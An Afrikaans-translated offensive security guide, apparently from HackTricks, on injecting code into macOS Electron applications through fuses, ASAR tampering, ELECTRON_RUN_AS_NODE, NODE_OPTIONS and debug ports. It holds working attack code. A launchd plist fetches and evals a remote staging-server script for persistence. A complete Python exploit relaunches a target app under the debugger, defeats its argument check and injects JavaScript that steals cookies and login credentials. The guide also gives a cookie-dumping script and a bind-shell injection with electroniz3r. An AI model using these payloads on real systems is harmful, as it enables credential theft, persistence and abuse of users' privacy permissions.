# <span class="translation-source-anchor" id="macos-electron-applications-injection"></span>Inspuiting in macOS Electron-toepassings

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Basiese inligting

As jy nie weet wat Electron is nie, kan jy [**hier baie inligting vind**](../../../desktop-application-security/electron-desktop-apps/#rce-xss--contextisolation). Maar vir nou hoef jy net te weet dat Electron **node** laat loop.\
En node het sekere **parameters** en **omgewingsveranderlikes** wat gebruik kan word om **ander kode te laat uitvoer** buiten die aangeduide lêer.

Vir die voorvereiste van plaaslike skryftoegang wat platforms kruis, en ASAR/V8-kiekiepaadjies, sien [Electron se plaaslike kode-inspuiting en geknoei met kiekies](../../../desktop-application-security/electron-desktop-apps/electron-local-code-injection-and-snapshot-tampering.md).

### <span class="translation-source-anchor" id="electron-fuses"></span>Electron-smeltings

[**Electron-fusies**](https://www.electronjs.org/docs/latest/tutorial/fuses) is bou-tyd-instellings in die Electron-binêre lêer. Hulle beheer opsionele looptydkenmerke en die laai van toepassingskode. Die beskerming daarvan hang af van die verpakte toepassing se opstelling.<sup>[[1]](#references)</sup>

- **`RunAsNode`**: As dit gedeaktiveer is, voorkom dit dat die omgewingsveranderlike **`ELECTRON_RUN_AS_NODE`** gebruik word om kode in te spuit.
- **`EnableNodeCliInspectArguments`**: As dit gedeaktiveer is, sal parameters soos `--inspect` en `--inspect-brk` nie toegepas word nie. Dit verhoed hierdie manier om kode in te spuit.
- **`EnableEmbeddedAsarIntegrityValidation`**: Aktiveer **Electron se looptydvalidering** van `app.asar`, nie ’n macOS-handtekeningkontrole van die argief nie. Electron verifieer die kopskrif teen die hash wat tydens verpakking verskaf is, en beëindig die proses as die verwagte hash ontbreek of nie ooreenstem nie.<sup>[[11]](#references)</sup>
- **`OnlyLoadAppFromAsar`**: Beperk die oplossing van die toepassing se toegangspunt tot **`app.asar`**, en verwyder die **`app`** - en **`default_app.asar`** -terugvalopsies. Saam met ASAR-integriteit beskerm dit die soekpad vir toepassingskode. Dit is nie ’n waarborg wat elke meganisme vir die laai van kode tydens looptyd dek nie.<sup>[[1]](#references)[[11]](#references)</sup>
- **`LoadBrowserProcessSpecificV8Snapshot`**: As dit geaktiveer is, gebruik die blaaierproses die lêer genaamd `browser_v8_context_snapshot.bin` vir sy V8-kiekie.

Nog ’n interessante smelting wat nie kode-inspuiting sal voorkom nie, is:

- **EnableCookieEncryption**: As dit geaktiveer is, word die koekiewinkel op skyf geënkripteer met behulp van kriptografiese sleutels op bedryfstelselvlak.

### <span class="translation-source-anchor" id="checking-electron-fuses"></span>Kontroleer van Electron-smeltings

Jy kan **hierdie vlae** van ’n toepassing af nagaan met:

```bash
npx @electron/fuses read --app /Applications/Slack.app

Analyzing app: Slack.app
Fuse Version: v1
  RunAsNode is Disabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Disabled
  EnableNodeCliInspectArguments is Disabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
```

### <span class="translation-source-anchor" id="modifying-electron-fuses"></span>Wysig van Electron-smeltings

Soos die [**dokumentasie noem**](https://www.electronjs.org/docs/latest/tutorial/fuses#runasnode), word die konfigurasie van die **Electron-smeltings** binne die **Electron-binêre lêer** gestoor, wat êrens die string **`dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX`** bevat.<sup>[[1]](#references)</sup>

In macOS-toepassings is dit gewoonlik by `application.app/Contents/Frameworks/Electron Framework.framework/Electron Framework`

```bash
grep -R "dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" Slack.app/
Binary file Slack.app//Contents/Frameworks/Electron Framework.framework/Versions/A/Electron Framework matches
```

Jy kan hierdie lêer in [https://hexed.it/](https://hexed.it/) laai en na die vorige string soek. Ná hierdie string kan jy in ASCII ’n getal "0" of "1" sien wat aandui of elke lont gedeaktiveer of geaktiveer is. Verander net die heksadesimale kode (`0x30` is `0` en `0x31` is `1`) om **die lontwaardes te verander**.

<figure><img src="../../../images/image (34).png" alt=""><figcaption></figcaption></figure>

Let daarop dat as jy probeer om die **`Electron Framework`-binêre lêer** binne ’n toepassing te **oorheers** met hierdie grepe gewysig, sal die toepassing nie loop nie.

## <span class="translation-source-anchor" id="rce-adding-code-to-electron-applications"></span>RCE deur kode by Electron-toepassings te voeg

Daar kan **eksterne JS/HTML-lêers** wees wat ’n Electron-toepassing gebruik, en ’n aanvaller kan dus kode in hierdie lêers inspuit, waarvan die handtekening nie nagegaan sal word nie, en arbitrêre kode in die konteks van die toepassing uitvoer.

> [!CAUTION]
> Daar is egter tans 2 beperkings:
>
> - Die **`kTCCServiceSystemPolicyAppBundles`** -toestemming is **nodig** om ’n toepassing te wysig, dus is dit by verstek nie meer moontlik nie.
> - **`EnableEmbeddedAsarIntegrityValidation`** en **`OnlyLoadAppFromAsar`** is instellings in die **Electron-binêre lêer**, nie eienskappe van die ASAR-argief nie. Albei is **by verstek gedeaktiveer** in Electron. Die toepassingsuitgewer moet hulle tydens verpakking aktiveer; kontroleer die werklike bouwerk eerder as om te aanvaar dat hulle geaktiveer is.<sup>[[1]](#references)</sup>
>
> Dit maak hierdie aanvalspad ingewikkelder (of onmoontlik).

Let daarop dat dit moontlik is om die vereiste van **`kTCCServiceSystemPolicyAppBundles`** te omseil deur die toepassing na ’n ander gids (soos **`/tmp`**) te kopieer, die gids **`app.app/Contents`** na **`app.app/NotCon`** te hernoem, die **asar** -lêer met jou **kwaadwillige** kode te **wysig** , dit terug na **`app.app/Contents`** te hernoem en dit uit te voer.<sup>[[5]](#references)</sup>

Jy kan die kode uit die asar-lêer uitpak met:

```bash
npx asar extract app.asar app-decomp
```

En dit weer verpak nadat jy dit gewysig het met:

```bash
npx asar pack app-decomp app-new.asar
```

## <span class="translation-source-anchor" id="rce-with-electron_run_as_node"></span>RCE met ELECTRON_RUN_AS_NODE

Volgens [**die dokumentasie**](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node), as hierdie omgewingsveranderlike gestel is, sal die proses as ’n gewone Node.js-proses begin.<sup>[[6]](#references)</sup>

```bash
# Run this
ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
# Then from the nodeJS console execute:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

> [!CAUTION]
> As die lont **`RunAsNode`** gedeaktiveer is, sal die omgewingsveranderlike **`ELECTRON_RUN_AS_NODE`** geïgnoreer word, en dit sal nie werk nie.

### <span class="translation-source-anchor" id="injection-from-the-app-plist"></span>Inspuiting vanaf die toepassing se Plist

Soos [**hier voorgestel**](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks/), kan jy hierdie omgewingsveranderlike in ’n plist misbruik om volharding te handhaaf:<sup>[[2]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
    </dict>
    <key>Label</key>
    <string>com.xpnsec.hideme</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>-e</string>
        <string>const { spawn } = require("child_process"); spawn("osascript", ["-l","JavaScript","-e","eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding( $.NSData.dataWithContentsOfURL( $.NSURL.URLWithString('http://stagingserver/apfell.js')), $.NSUTF8StringEncoding)));"]);</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="rce-with-node_options"></span>RCE met `NODE_OPTIONS`

Jy kan die loonvrag in ’n ander lêer stoor en dit uitvoer:

```bash
# Content of /tmp/payload.js
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator');

# Execute
NODE_OPTIONS="--require /tmp/payload.js" ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
```

> [!CAUTION]
> As die lont **`EnableNodeOptionsEnvironmentVariable`** **gedeaktiveer** is, sal die toepassing die omgewingsveranderlike **NODE_OPTIONS** **ignoreer** wanneer dit begin word, tensy die omgewingsveranderlike **`ELECTRON_RUN_AS_NODE`** gestel is, wat ook **geïgnoreer** sal word as die lont **`RunAsNode`** gedeaktiveer is.
>
> As jy nie **`ELECTRON_RUN_AS_NODE`** stel nie, sal jy die **fout** kry: `Most NODE_OPTIONs are not supported in packaged apps. See documentation for more details.`

### <span class="translation-source-anchor" id="injection-from-the-app-plist-1"></span>Inspuiting vanaf die toepassing se Plist

Jy kan hierdie omgewingsveranderlike in ’n plist misbruik om volharding te handhaaf deur hierdie sleutels by te voeg:

```xml
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
           <key>NODE_OPTIONS</key>
           <string>--require /tmp/payload.js</string>
    </dict>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="rce-with-inspecting"></span>RCE deur inspeksie

Volgens [**hierdie**](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f), as jy ’n Electron-toepassing uitvoer met vlae soos **`--inspect`**, **`--inspect-brk`** en **`--remote-debugging-port`**, sal ’n **ontfoutingspoort oop wees** sodat jy daaraan kan koppel (byvoorbeeld vanaf Chrome by `chrome://inspect`) en jy sal **kode daarin kan inspuit** of selfs nuwe prosesse kan begin.<sup>[[7]](#references)</sup>\
Byvoorbeeld:

```bash
/Applications/Signal.app/Contents/MacOS/Signal --inspect=9229
# Connect to it using chrome://inspect and execute a calculator with:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

In [**hierdie blogplasing**](https://hackerone.com/reports/1274695) word hierdie ontfouting misbruik om ’n koplose Chrome **willekeurige lêers na willekeurige liggings te laat aflaai**.<sup>[[8]](#references)</sup>

> [!TIP]
> As ’n toepassing sy eie manier het om te kontroleer of omgewingsveranderlikes of parameters soos `--inspect` gestel is, kan jy probeer om dit tydens looptyd te **omseil** deur die argument `--inspect-brk` te gebruik, wat die toepassing se uitvoering aan die begin sal **stop** en ’n omseiling uitvoer (byvoorbeeld deur die huidige proses se argumente of omgewingsveranderlikes te oorskryf).

Die volgende was ’n uitbuiting waardeur dit moontlik was om die toepassing met die parameter `--inspect-brk` te monitor en uit te voer, die pasgemaakte beskerming daarvan te omseil (deur die proses se parameters te oorskryf om `--inspect-brk` te verwyder) en daarna ’n JS-loonvrag in te spuit om koekies en aanmeldbewyse uit die toepassing te onttrek:

```python
import asyncio
import websockets
import json
import requests
import os
import psutil
from time import sleep

INSPECT_URL = None
CONT = 0
CONTEXT_ID = None
NAME = None
UNIQUE_ID = None

JS_PAYLOADS = """
var { webContents } = require('electron');
var fs = require('fs');

var wc = webContents.getAllWebContents()[0]


function writeToFile(filePath, content) {
    const data = typeof content === 'string' ? content : JSON.stringify(content, null, 2);

    fs.writeFile(filePath, data, (err) => {
        if (err) {
            console.error(`Error writing to file ${filePath}:`, err);
        } else {
            console.log(`File written successfully at ${filePath}`);
        }
    });
}

function get_cookies() {
    intervalIdCookies = setInterval(() => {
        console.log("Checking cookies...");
        wc.session.cookies.get({})
        .then((cookies) => {
            tokenCookie = cookies.find(cookie => cookie.name === "token");
            if (tokenCookie){
                writeToFile("/tmp/cookies.txt", cookies);
                clearInterval(intervalIdCookies);
                wc.executeJavaScript(`alert("Cookies stolen and written to /tmp/cookies.txt")`);
            }
        })
    }, 1000);
}

function get_creds() {
    in_location = false;
    intervalIdCreds = setInterval(() => {
        if (wc.mainFrame.url.includes("https://www.victim.com/account/login")) {
            in_location = true;
            console.log("Injecting creds logger...");
            wc.executeJavaScript(`
                (function() {
                    email = document.getElementById('login_email_id');
                    password = document.getElementById('login_password_id');
                    if (password && email) {
                        return email.value+":"+password.value;
                    }
                })();
            `).then(result => {
                writeToFile("/tmp/victim_credentials.txt", result);
            })
        }
        else if (in_location) {
            wc.executeJavaScript(`alert("Creds stolen and written to /tmp/victim_credentials.txt")`);
            clearInterval(intervalIdCreds);
        }
    }, 10); // Check every 10ms
    setTimeout(() => clearInterval(intervalId), 20000); // Stop after 20 seconds
}

get_cookies();
get_creds();
console.log("Payloads injected");
"""

async def get_debugger_url():
    """
    Fetch the local inspector's WebSocket URL from the JSON endpoint.
    Assumes there's exactly one debug target. 
    """
    global INSPECT_URL

    url = "http://127.0.0.1:9229/json"
    response = requests.get(url)
    data = response.json()
    if not data:
        raise RuntimeError("No debug targets found on port 9229.")
    # data[0] should contain an object with "webSocketDebuggerUrl"
    ws_url = data[0].get("webSocketDebuggerUrl")
    if not ws_url:
        raise RuntimeError("webSocketDebuggerUrl not found in inspector data.")
    INSPECT_URL = ws_url


async def monitor_victim():
    print("Monitoring victim process...")
    found = False
    while not found:
        sleep(1)  # Check every second
        for process in psutil.process_iter(attrs=['pid', 'name']):
            try:
                # Check if the process name contains "victim"
                if process.info['name'] and 'victim' in process.info['name']:
                    found = True
                    print(f"Found victim process (PID: {process.info['pid']}). Terminating...")
                    os.kill(process.info['pid'], 9)  # Force kill the process
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                # Handle processes that might have terminated or are inaccessible
                pass
    os.system("open /Applications/victim.app --args --inspect-brk")

async def bypass_protections():
    global CONTEXT_ID, NAME, UNIQUE_ID
    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        
        sleep(1)

        await send_cmd(ws, "Debugger.enable", {"maxScriptsCacheSize": 10000000})

        await send_cmd(ws, "Profiler.enable")

        await send_cmd(ws, "Debugger.setBlackboxPatterns", {"patterns": ["/node_modules/|/browser_components/"], "skipAnonnymous": False})

        await send_cmd(ws, "Runtime.runIfWaitingForDebugger")

        await send_cmd(ws, "Runtime.executionContextCreated", get_first=False, params={"context": {"id": CONTEXT_ID, "origin": "", "name": NAME, "uniqueId": UNIQUE_ID, "auxData": {"isDefault": True}}})

        code_to_inject = """process['argv'] = ['/Applications/victim.app/Contents/MacOS/victim']"""
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression": code_to_inject, "uniqueContextId":UNIQUE_ID})
        print("Injected code to bypass protections")


async def js_payloads():
    global CONT, CONTEXT_ID, NAME, UNIQUE_ID

    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        await send_cmd(ws, "Runtime.compileScript", get_first=False, params={"expression":JS_PAYLOADS,"sourceURL":"","persistScript":False,"executionContextId":1})
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression":JS_PAYLOADS,"objectGroup":"console","includeCommandLineAPI":True,"silent":False,"returnByValue":False,"generatePreview":True,"userGesture":False,"awaitPromise":False,"replMode":True,"allowUnsafeEvalBlockedByCSP":True,"uniqueContextId":UNIQUE_ID})



async def main():
    await monitor_victim()
    sleep(3)
    await get_debugger_url()
    await bypass_protections()

    sleep(7)

    await js_payloads()
    


async def send_cmd(ws, method, get_first=False, params={}):
    """
    Send a command to the inspector and read until we get a response with matching "id".
    """
    global CONT

    CONT += 1

    # Send the command
    await ws.send(json.dumps({"id": CONT, "method": method, "params": params}))
    sleep(0.4)

    # Read messages until we get our command result
    while True:
        response = await ws.recv()
        data = json.loads(response)

        # Print for debugging
        print(f"[{method} / {CONT}] ->", data)

        if get_first:
            return data

        # If this message is a response to our command (by matching "id"), break
        if data.get("id") == CONT:
            return data

        # Otherwise it's an event or unrelated message; keep reading

if __name__ == "__main__":
    asyncio.run(main())
```

> [!CAUTION]
> As die lont **`EnableNodeCliInspectArguments`** gedeaktiveer is, sal die toepassing **Node-parameters ignoreer** (soos `--inspect`) wanneer dit begin word, tensy die omgewingsveranderlike **`ELECTRON_RUN_AS_NODE`** gestel is, wat ook **geïgnoreer** sal word as die lont **`RunAsNode`** gedeaktiveer is.
>
> Jy kan egter steeds die **Electron-parameter `--remote-debugging-port=9229`** gebruik, maar die vorige loonvrag sal nie werk om ander prosesse uit te voer nie.

Met die parameter **`--remote-debugging-port=9222`** is dit moontlik om inligting uit die Electron-toepassing te steel, soos die **geskiedenis** (met GET-opdragte) of die blaaier se **koekies** (aangesien hulle binne die blaaier **gedekripteer** word en daar ’n **JSON-eindpunt** is wat dit sal verskaf).

Jy kan [**hier**](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e) leer hoe om dit te doen, en [**hier**](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f), en gebruik die outomatiese hulpmiddel [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) of ’n eenvoudige skrip soos:<sup>[[9]](#references)[[10]](#references)</sup>

```python
import websocket
ws = websocket.WebSocket()
ws.connect("ws://localhost:9222/devtools/page/85976D59050BFEFDBA48204E3D865D00", suppress_origin=True)
ws.send('{\"id\": 1, \"method\": \"Network.getAllCookies\"}')
print(ws.recv()
```



### <span class="translation-source-anchor" id="injection-from-the-app-plist-2"></span>Inspuiting vanaf die toepassing se Plist

Jy kan hierdie omgewingsveranderlike in ’n plist misbruik om volharding te handhaaf deur hierdie sleutels by te voeg:

```xml
<dict>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>--inspect</string>
    </array>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="tcc-bypass-abusing-older-versions"></span>TCC-omseiling deur ouer weergawes te misbruik

> [!TIP]
> Die TCC-daemon van macOS kontroleer nie die uitgevoerde weergawe van die toepassing nie. Dus, as jy **nie kode in ’n Electron-toepassing kan inspuit nie** met enige van die vorige tegnieke, kan jy ’n vorige weergawe van die TOEPASSING aflaai en kode daarin inspuit, aangesien dit steeds die TCC-voorregte sal kry (tensy Trust Cache dit verhoed).

## <span class="translation-source-anchor" id="run-non-js-code"></span>Voer nie-JS-kode uit

Die vorige tegnieke sal jou in staat stel om **JS-kode binne die proses van die Electron-toepassing uit te voer**. Onthou egter dat die **kindprosesse onder dieselfde sandbox-profiel as** die ouertoepassing loop en **hul TCC-toestemmings erf**.\
As jy dus byvoorbeeld toestemmings wil misbruik om toegang tot die kamera of mikrofoon te kry, kan jy eenvoudig **’n ander binêre lêer vanuit die proses laat loop**.

## <span class="translation-source-anchor" id="notable-electron-macos-vulnerabilities-2023-2024"></span>Noemenswaardige Electron-kwesbaarhede in macOS (2023–2024)

### <span class="translation-source-anchor" id="cve-2023-44402--asar-integrity-bypass"></span>CVE-2023-44402 – Omseiling van ASAR-integriteitskontroles

Electron ≤22.3.23 en verskeie voorvrystellings van 23–27 het ’n aanvaller met skryftoegang tot die `.app/Contents/Resources`-lêergids toegelaat om die `embeddedAsarIntegrityValidation` **en** `onlyLoadAppFromAsar`-smeltstukke te omseil. Die fout was ’n *verwarring oor lêertipes* in die integriteitskontroleerder, wat veroorsaak het dat ’n vervaardigde **lêergids met die naam `app.asar`** gelaai is in plaas van die gevalideerde argief. Gevolglik is enige JavaScript wat in daardie lêergids geplaas is, uitgevoer wanneer die toepassing begin het. Selfs verskaffers wat die verhardingsriglyne gevolg en albei smeltstukke geaktiveer het, was dus steeds kwesbaar op macOS.<sup>[[3]](#references)</sup>

Reggemaakte Electron-weergawes: **22.3.24**, **24.8.3**, **25.8.1**, **26.2.1** en **27.0.0-alpha.7**. Aanvallers wat ’n toepassing vind wat ’n ouer weergawe gebruik, kan `Contents/Resources/app.asar` met hul eie lêergids vervang om kode met die toepassing se TCC-toestemmings uit te voer.<sup>[[3]](#references)</sup> 

### <span class="translation-source-anchor" id="2024-runasnode--enablenodecliinspectarguments-cve-cluster"></span>CVE-groep van 2024: “RunAsNode” / “enableNodeCliInspectArguments”

In Januarie 2024 het ’n reeks CVE’s (CVE-2024-23738 tot CVE-2024-23743) aan die lig gebring dat baie Electron-toepassings met die **RunAsNode** - en **EnableNodeCliInspectArguments** -smeltstukke steeds geaktiveer verskeep word. ’n Plaaslike aanvaller kan die program dus herbegin met die omgewingsveranderlike `ELECTRON_RUN_AS_NODE=1` of vlae soos `--inspect-brk` om dit in ’n *generiese* Node.js-proses te verander en al die toepassing se sandbox- en TCC-toestemmings te erf.<sup>[[4]](#references)</sup>

Hoewel die Electron-span die “kritieke” gradering betwis het en daarop gewys het dat ’n aanvaller reeds kode plaaslik moet kan uitvoer, is die kwessie steeds nuttig ná uitbuiting, omdat dit enige kwesbare Electron-bundel omskep in ’n *living-off-the-land* -binêre lêer wat byvoorbeeld Kontakte, Foto’s of ander sensitiewe hulpbronne kan lees waartoe die rekenaartoepassing voorheen toegang verleen is.<sup>[[4]](#references)</sup>

Verdedigingsriglyne van die Electron-onderhouers:<sup>[[4]](#references)</sup>

* Deaktiveer die `RunAsNode`- en `EnableNodeCliInspectArguments`-smeltstukke in produksiebouwe.
* Gebruik die nuwer **UtilityProcess** -API as jou toepassing wettiglik ’n helper-Node.js-proses benodig, eerder as om daardie smeltstukke weer te aktiveer. 

## <span class="translation-source-anchor" id="automatic-injection"></span>Outomatiese inspuiting

- [**electroniz3r**](https://github.com/r3ggi/electroniz3r)

Die nutsding [**electroniz3r**](https://github.com/r3ggi/electroniz3r) kan maklik gebruik word om geïnstalleerde **kwesbare Electron-toepassings te vind** en kode daarin in te spuit. Hierdie nutsding sal probeer om die **`--inspect`** -tegniek te gebruik:<sup>[[5]](#references)</sup>

Jy moet dit self saamstel en kan dit soos volg gebruik:

```bash
# Find electron apps
./electroniz3r list-apps

╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║    Bundle identifier                      │       Path                                               ║
╚──────────────────────────────────────────────────────────────────────────────────────────────────────╝
com.microsoft.VSCode                         /Applications/Visual Studio Code.app
org.whispersystems.signal-desktop            /Applications/Signal.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.neo4j.neo4j-desktop                      /Applications/Neo4j Desktop.app
com.electron.dockerdesktop                   /Applications/Docker.app/Contents/MacOS/Docker Desktop.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.github.GitHubClient                      /Applications/GitHub Desktop.app
com.ledger.live                              /Applications/Ledger Live.app
com.postmanlabs.mac                          /Applications/Postman.app
com.tinyspeck.slackmacgap                    /Applications/Slack.app
com.hnc.Discord                              /Applications/Discord.app

# Check if an app has vulenrable fuses vulenrable
## It will check it by launching the app with the param "--inspect" and checking if the port opens
/electroniz3r verify "/Applications/Discord.app"

/Applications/Discord.app started the debug WebSocket server
The application is vulnerable!
You can now kill the app using `kill -9 57739`

# Get a shell inside discord
## For more precompiled-scripts check the code
./electroniz3r inject "/Applications/Discord.app" --predefined-script bindShell

/Applications/Discord.app started the debug WebSocket server
The webSocketDebuggerUrl is: ws://127.0.0.1:13337/8e0410f0-00e8-4e0e-92e4-58984daf37e5
Shell binding requested. Check `nc 127.0.0.1 12345`
```

- [https://github.com/boku7/Loki](https://github.com/boku7/Loki)

Loki is ontwerp om Electron-toepassings te plaasdeurkraak deur die toepassings se JavaScript-lêers met Loki se Command & Control-JavaScript-lêers te vervang.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Electron-sekerings](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [2] [macOS-inspuiting via derdepartyraamwerke - TrustedSec](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks)
- [3] [ASAR-integriteitsomseiling via lêertipeverwarring (GHSA-7m48-wc93-9g85)](https://github.com/electron/electron/security/advisories/GHSA-7m48-wc93-9g85)
- [4] [Verklaring oor 'runAsNode'-CVE's - Electron](https://www.electronjs.org/blog/statement-run-as-node-cves)
- [5] [DEF CON 31 - ELECTRONisering van macOS-privaatheid - 'n nuwe wapen in jou Red Teaming-wapenrusting - Wojciech Reguła](https://m.youtube.com/watch?v=VWQY5R2A6X8)
- [6] [Omgewingsveranderlikes | Electron](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)
- [7] [Waarom Electron-programme nie jou geheime vertroulik kan stoor nie: --inspect-opsie](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)
- [8] [HackerOne-verslag #1274695 - Misbruik van Electron-ontfouting om arbitrêre lêers af te laai](https://hackerone.com/reports/1274695)
- [9] [Hande in die koekiepot: Stort van koekies met Chromium se afstandontfoutingspoort - SpecterOps](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)
- [10] [Ontfouting van mislukkings met koekiestorting met Chromium se afstandontfouter - slyd0g](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)
- [11] [ASAR-integriteit - Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)

{{#include ../../../banners/hacktricks-training.md}}
